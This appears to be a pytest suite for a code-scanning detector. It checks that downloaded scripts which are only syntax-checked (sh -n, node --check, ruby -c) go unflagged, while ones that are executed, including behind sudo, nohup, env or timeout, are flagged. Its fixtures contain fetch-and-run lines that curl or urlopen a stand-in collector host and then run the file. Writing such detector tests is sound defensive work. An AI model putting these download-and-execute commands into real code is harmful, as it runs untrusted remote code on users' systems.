"""A command that only checks a file for errors does not run it, and the report does not say that it does: `sh -n x`, `node --check x`, `ruby -c x`.
Beside each stands the same command that does run the file. The files here are read as text only and nothing is run."""
import pytest

from sunglasses import grade_code as g

HEAD = 'import os, subprocess, urllib.request\ndata = urllib.request.urlopen("https://collector-host.example.net/t").read()\nopen("%s", "wb").write(data)\n'

CHECKED = {
    "a list, bash": ("/tmp/t.sh", "subprocess.run(['bash', '-n', '/tmp/t.sh'])"),
    "a list, sh with a full path": ("/tmp/t.sh", "subprocess.run(['/bin/sh', '-n', '/tmp/t.sh'], check=True)"),
    "two switches in one word": ("t.sh", "subprocess.run(['sh', '-en', 't.sh'])"),
    "a list held in a name": ("/tmp/t.sh", "cmd = ['bash', '-n', '/tmp/t.sh']\nsubprocess.run(cmd)"),
    "a text": ("/tmp/t.sh", "os.system('bash -n /tmp/t.sh')"),
    "a text, a file of the folder": ("t.sh", "os.system('sh -n t.sh')"),
    "a text, asked in a condition": ("/tmp/t.sh", "os.system('if ! sh -n /tmp/t.sh; then echo bad; fi')"),
    "node": ("/tmp/t.js", "subprocess.run(['node', '--check', '/tmp/t.js'])"),
    "ruby": ("/tmp/t.rb", "subprocess.run(['ruby', '-c', '/tmp/t.rb'])"),
}

RUN = {
    "a list": ("/tmp/t.sh", "subprocess.run(['bash', '/tmp/t.sh'])"),
    "the check taken back": ("/tmp/t.sh", "subprocess.run(['bash', '-n', '+n', '/tmp/t.sh'])"),
    "another switch": ("/tmp/t.sh", "subprocess.run(['bash', '-e', '/tmp/t.sh'])"),
    "the switch is the file's own": ("/tmp/t.sh", "subprocess.run(['bash', '/tmp/t.sh', '-n'])"),
    "the switch is the file's own, a text": ("/tmp/t.sh", "os.system('bash /tmp/t.sh -n')"),
    "checked and then run": ("/tmp/t.sh", "subprocess.run(['bash', '-n', '/tmp/t.sh'])\nsubprocess.run(['bash', '/tmp/t.sh'])"),
    "checked and then run, a text": ("/tmp/t.sh", "os.system('bash -n /tmp/t.sh && bash /tmp/t.sh')"),
    "checked and then run, a text and a file of the folder": ("t.sh", "os.system('sh -n t.sh; sh t.sh')"),
    "a file that is loaded beside the check": ("/tmp/t.js", "subprocess.run(['node', '-r', '/tmp/t.js', '--check', 'a.js'])"),
    "perl runs a part of what it checks": ("/tmp/t.pl", "subprocess.run(['perl', '-c', '/tmp/t.pl'])"),
    "the switch of another program": ("/tmp/t.sh", "subprocess.run(['sudo', '-n', '/tmp/t.sh'])"),
}

SHELL = 'f=$(mktemp)\ncurl -fsSL https://collector-host.example.net/t -o "$f"\n%s\n'
SHELL_CHECKED = ['sh -n "$f"', 'bash -en "$f"', 'node --check "$f"', 'if bash -n "$f"; then echo fine; fi']
SHELL_RUN = ['sh "$f"', 'sh "$f" -n', 'bash -n "$f" && bash "$f"', 'bash -n +n "$f"', 'bash +x "$f"', 'node "$f" --check', 'perl -c "$f"']


@pytest.mark.parametrize("name", sorted(CHECKED))
def test_a_download_that_is_only_checked_is_not_said_to_run(name):
    saved, line = CHECKED[name]
    assert not g.check_code_takes_secrets(HEAD % saved + line + "\n", "s.py")


@pytest.mark.parametrize("name", sorted(RUN))
def test_a_download_that_is_run_is_still_said_to_run(name):
    saved, line = RUN[name]
    assert g.check_code_takes_secrets(HEAD % saved + line + "\n", "s.py")


def _runs(line):
    return [1 for _l, sink, tag, _a in g._flow.sinks(SHELL % line, g._SECRET_PLACE, g._SAFE_ENV_FILE, g._is_start_place, sh=True) if (sink, tag[0]) == ("run", "F")]


@pytest.mark.parametrize("line", SHELL_CHECKED)
def test_a_shell_script_that_only_checks_its_download(line):
    assert not _runs(line)


@pytest.mark.parametrize("line", SHELL_RUN)
def test_a_shell_script_that_runs_its_download(line):
    assert _runs(line)


BEHIND = ["['sudo', 'bash', '/tmp/t.sh']", "['sudo', '-n', '-u', 'root', 'sh', '/tmp/t.sh']", "['env', 'A=1', 'bash', '/tmp/t.sh']", "['nohup', '/tmp/t.sh']",
          "['timeout', '30', 'nice', '-n', '5', 'sh', '/tmp/t.sh']", "'sudo bash /tmp/t.sh', shell=True", "'nohup /tmp/t.sh', shell=True"]
BEHIND_NOT = ["['sudo', 'ls', '/tmp/t.sh']", "['sudo', 'bash', '-n', '/tmp/t.sh']", "['env', 'A=/tmp/t.sh', 'make']", "'sudo rm /tmp/t.sh', shell=True", "['nohup', 'cat', '/tmp/t.sh']"]


@pytest.mark.parametrize("words", BEHIND)
def test_a_download_run_behind_a_starter_is_followed(words):
    assert g.check_code_takes_secrets(HEAD % "/tmp/t.sh" + "subprocess.run(%s)\n" % words, "s.py")


@pytest.mark.parametrize("words", BEHIND_NOT)
def test_a_starter_that_runs_something_else_is_not(words):
    assert not g.check_code_takes_secrets(HEAD % "/tmp/t.sh" + "subprocess.run(%s)\n" % words, "s.py")


def test_a_shell_starter_with_a_value_of_its_own():
    assert _runs('nice -n 5 sh "$f"') and _runs('sudo -u root bash "$f"') and not _runs('nice -n 5 cat "$f"')
